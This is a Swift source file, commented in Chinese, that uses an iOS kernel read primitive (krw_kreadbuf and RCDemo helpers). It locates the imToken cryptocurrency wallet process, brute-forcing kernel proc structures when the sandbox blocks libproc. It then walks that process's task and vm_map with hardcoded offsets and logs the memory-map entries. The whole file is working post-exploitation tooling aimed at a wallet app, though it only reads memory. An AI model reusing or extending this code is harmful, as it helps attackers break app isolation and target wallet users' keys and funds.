// HZMem — 只读：定位 imToken 进程的 task / vm_map，并读 vm_map 头部与条目
// 全部只读（krw_kreadbuf），不写任何内核/用户内存。
import Foundation

enum HZMem {

    /// 用 libproc 的 proc_listpids + proc_name 找 imToken 的 pid
    static var lastDiag = ""

    static func findPid(named needle: String) -> pid_t {
        let count = 4096
        var pids = [pid_t](repeating: 0, count: count)
        let bytes: Int32 = pids.withUnsafeMutableBufferPointer { buf in
            guard let base = buf.baseAddress else { return 0 }
            return proc_listpids(1, 0, UnsafeMutableRawPointer(base), Int32(buf.count * MemoryLayout<pid_t>.stride))
        }
        var diag = "proc_listpids bytes=\(bytes)"
        if bytes <= 0 { lastDiag = diag; return -1 }
        let n = Int(bytes) / MemoryLayout<pid_t>.stride
        diag += " n=\(n)"
        let lc = needle.lowercased()
        var named = 0
        var sample: [String] = []
        var found: pid_t = -1
        for i in 0..<n {
            let p = pids[i]
            if p <= 0 { continue }
            var nm = [CChar](repeating: 0, count: 64)
            let r = proc_name(p, &nm, 64)
            if r > 0 {
                named += 1
                let s = String(cString: nm)
                if sample.count < 10 { sample.append("\(p):\(s)") }
                let l = s.lowercased()
                if found < 0 && (l.contains(lc) || l.contains("im.token") || l.contains("im token")) { found = p }
            }
        }
        diag += " named=\(named) sample=[\(sample.joined(separator: ", "))]"
        lastDiag = diag
        return found
    }

    /// 把内核内存一段按可打印 ASCII 打出来（不可打印字节换成 '.'）
    static func dumpAscii(base: UInt64, len: Int, label: String, log: (String) -> Void) {
        var buf = [UInt8](repeating: 0, count: len)
        let rc = krw_kreadbuf(base, &buf, len)
        if rc != 0 { log("HZMem: dump \(label) rc=\(rc)"); return }
        let bytes = buf.map { ($0 >= 0x20 && $0 < 0x7f) ? $0 : UInt8(0x2e) }
        log("HZMem: dump \(label) @" + String(format: "0x%llx", base) + " ascii=[" + (String(bytes: bytes, encoding: .ascii) ?? "") + "]")
    }

    /// libproc 被沙盒挡住（proc_listpids 返回 0）时的 fallback：
    /// 用 krw 的 pid_hash 逐个 pid 解析 proc，读布局给出的 proc_name 偏移比对 imToken
    /// 带诊断：resolved/readOK 计数、名字样例、本进程 proc 的 0x500..0x620 ASCII dump（用来核对真实偏移）
    static func bruteFindPid(log: (String) -> Void) -> pid_t {
        let nameOff: UInt64 = UInt64(RCDemoCurrentLayout()?.pointee.proc_name ?? 0x55c)
        log(String(format: "HZMem: brute scan pid 1..2500, layout proc_name offset=0x%llx", nameOff))
        var resolved = 0
        var readOK = 0
        var samples: [String] = []
        let selfPid = Int(getpid())
        for i in 1...2500 {
            let pid = pid_t(i)
            var proc: UInt64 = 0
            if RCDemoResolveProcByPID(pid, &proc), proc != 0 {
                resolved += 1
                if i == selfPid {
                    dumpAscii(base: proc + 0x500, len: 0x120, label: "self proc pid \(i)", log: log)
                }
                var buf = [CChar](repeating: 0, count: 33)
                let rc = krw_kreadbuf(proc + nameOff, &buf, 32)
                if rc == 0 {
                    readOK += 1
                    let nm = String(cString: buf)
                    if samples.count < 14 {
                        let clean = nm.map { ($0.isASCII && $0.asciiValue! >= 0x20 && $0.asciiValue! < 0x7f) ? $0 : "_" }
                        samples.append("\(i):" + String(clean))
                    }
                    let l = nm.lowercased()
                    if l.contains("imtoken") || l.contains("im.token") || l.contains("im token") {
                        log("HZMem: brute found pid=\(pid) proc=\(proc) name=\(nm)")
                        return pid
                    }
                }
            }
            if i % 250 == 0 { log("HZMem: brute scanned up to pid \(i)") }
        }
        log("HZMem: brute stats resolved=\(resolved) readOK=\(readOK) sample=[\(samples.joined(separator: " | "))]")
        return -1
    }

    /// 只读：imToken pid → proc → proc_ro → task → vm_map → 头部 / 条目
    static func run(log: (String) -> Void) -> String {
        var out: [String] = []
        func emit(_ s: String) { out.append(s); log(s) }

        var pid = findPid(named: "imtoken")
        emit("HZMem: imToken pid = \(pid)")
        emit("HZMem diag: " + lastDiag)
        if pid <= 0 {
            emit("HZMem: libproc 被挡 → 用 krw pid_hash 扫 pid 1..2500 找 imToken…")
            pid = bruteFindPid(log: emit)
            emit("HZMem: brute imToken pid = \(pid)")
        }
        guard pid > 0 else { return out.joined(separator: "\n") }

        var proc: UInt64 = 0
        guard RCDemoResolveProcByPID(pid, &proc), proc != 0 else {
            emit("HZMem: RCDemoResolveProcByPID failed")
            return out.joined(separator: "\n")
        }
        emit(String(format: "HZMem: imToken proc=0x%016llx", proc))

        var roRaw: UInt64 = 0
        var e = krw_kreadbuf(proc + 0x18, &roRaw, 8)
        let procRO = e == 0 ? RCDemoPointerForAccess(roRaw) : 0
        emit(String(format: "HZMem: proc_ro=0x%016llx rc=%d", procRO, e))
        guard procRO != 0 else { return out.joined(separator: "\n") }

        var taskRaw: UInt64 = 0
        e = krw_kreadbuf(procRO + 0x8, &taskRaw, 8)
        let task = e == 0 ? RCDemoPointerForAccess(taskRaw) : 0
        emit(String(format: "HZMem: task=0x%016llx rc=%d", task, e))
        guard task != 0 else { return out.joined(separator: "\n") }

        var mapRaw: UInt64 = 0
        e = krw_kreadbuf(task + 0x28, &mapRaw, 8)
        let map = e == 0 ? RCDemoPointerForAccess(mapRaw) : 0
        emit(String(format: "HZMem: map=0x%016llx rc=%d", map, e))
        guard map != 0 else { return out.joined(separator: "\n") }

        // 把 vm_map 前 0x60 字节原样导出（12 个 qword），用来核对 hdr/links/nentries 的真实偏移
        var mapDump = [UInt64](repeating: 0, count: 12)
        if krw_kreadbuf(map, &mapDump, 0x60) == 0 {
            let q = mapDump.enumerated().map { String(format: "+%02x=0x%016llx", $0.offset * 8, $0.element) }.joined(separator: " ")
            emit("HZMem: map dump " + q)
        } else {
            emit("HZMem: map dump failed")
        }

        // vm_map.hdr at map+0x10 ; hdr.links.next at hdr+0x8 ; hdr.nentries at hdr+0x20
        var hdrNext: UInt64 = 0
        var nentries: UInt32 = 0
        _ = krw_kreadbuf(map + 0x18, &hdrNext, 8)
        _ = krw_kreadbuf(map + 0x30, &nentries, 4)
        emit(String(format: "HZMem: map hdr.next=0x%016llx nentries=%u", hdrNext, nentries))

        var cur = RCDemoPointerForAccess(hdrNext)
        for i in 0..<5 {
            if cur == 0 { break }
            var start: UInt64 = 0
            var end: UInt64 = 0
            var nxt: UInt64 = 0
            _ = krw_kreadbuf(cur + 0x10, &start, 8)
            _ = krw_kreadbuf(cur + 0x18, &end, 8)
            _ = krw_kreadbuf(cur + 0x8, &nxt, 8)
            emit(String(format: "HZMem: entry[%d] @0x%016llx start=0x%016llx end=0x%016llx next=0x%016llx", i, cur, start, end, nxt))
            cur = RCDemoPointerForAccess(nxt)
        }
        return out.joined(separator: "\n")
    }
}
